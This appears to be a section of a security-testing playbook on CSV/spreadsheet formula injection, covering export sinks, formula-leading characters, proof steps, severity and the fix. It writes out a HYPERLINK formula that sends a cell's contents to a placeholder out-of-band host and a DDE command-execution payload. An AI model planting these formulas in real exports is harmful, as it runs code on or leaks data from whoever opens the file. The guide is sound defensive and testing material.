# CSV / formula (spreadsheet) injection — CWE-1236 (distinct from stored XSS)

A user-controlled value lands in a field later EXPORTED to CSV/XLSX/TSV (or a Sheets import). If the export
doesn't neutralise formula-leading characters, the cell is interpreted as a FORMULA when the victim opens the
file in Excel / LibreOffice / Google Sheets — code runs on the VICTIM's machine, not the server. Different
class from the stored-XSS at the same export sink (XSS = HTML render in a report viewer/email; formula
injection = spreadsheet formula execution). Emit as its OWN finding (CWE-1236) via `reporting`, NOT as XSS.

## Where it lands (same export sinks `render_surfaces.md` already enumerates)
Any field that flows into an export/report: name, address, description, note, filename, `User-Agent` (admin
log export), coupon/tag, support-ticket body, invoice line, "export to Excel/CSV" buttons, analytics download.

## Formula-leading characters (a cell STARTING with one is evaluated)
`=`  `+`  `-`  `@`  plus leading TAB (0x09) / CR (0x0D) that some writers strip to expose a following `=`.

## Benign proof ladder (NEVER ship a DDE/command payload at a live recipient)
```
=1+1                      # opens as 2  -> the cell was EVALUATED = injection confirmed (fully benign)
=1+1|'                    # survives naive quote-wrap checks
@SUM(1+1)                 # @ variant (legacy)
=HYPERLINK("https://TOKEN.oob.example/?"&A1,"x")   # a CLICK exfils a neighbour cell (attributable, opt-in)
```
- **Confirm with `=1+1`→`2`** (or the formula visible un-escaped in the downloaded file). STOP there.
- The weaponised forms (DDE `=cmd|'/C calc'!A1`, `=WEBSERVICE()` / `=IMPORTXML()` out-of-band pull) are the
  IMPACT statement — describe the capability, do NOT detonate at a real recipient. Approval-gated; the opener
  must be a tester-owned machine/sheet.

## Confirm / rate
Confirmed by the exported artefact: the value STARTS with a formula char AND is not prefixed/escaped (no leading
`'`, no `\t`-neutralisation, not wrapped). Impact = who opens the export (an ADMIN opening a user-data export =
cross-privilege, higher severity) × what the formula reaches (DDE/command exec vs data-exfil via
`=HYPERLINK`/`=WEBSERVICE`). Proper fix = prefix `'` or wrap the cell when any formula-leading char is present.

## De-dupe / routing
NOT stored XSS (different consumer + sink semantics). If the same field ALSO renders as HTML, that XSS is a
separate finding owned by `xss-stored`. Benign: `=1+1` only; no command/DDE detonation; tester-owned opener.
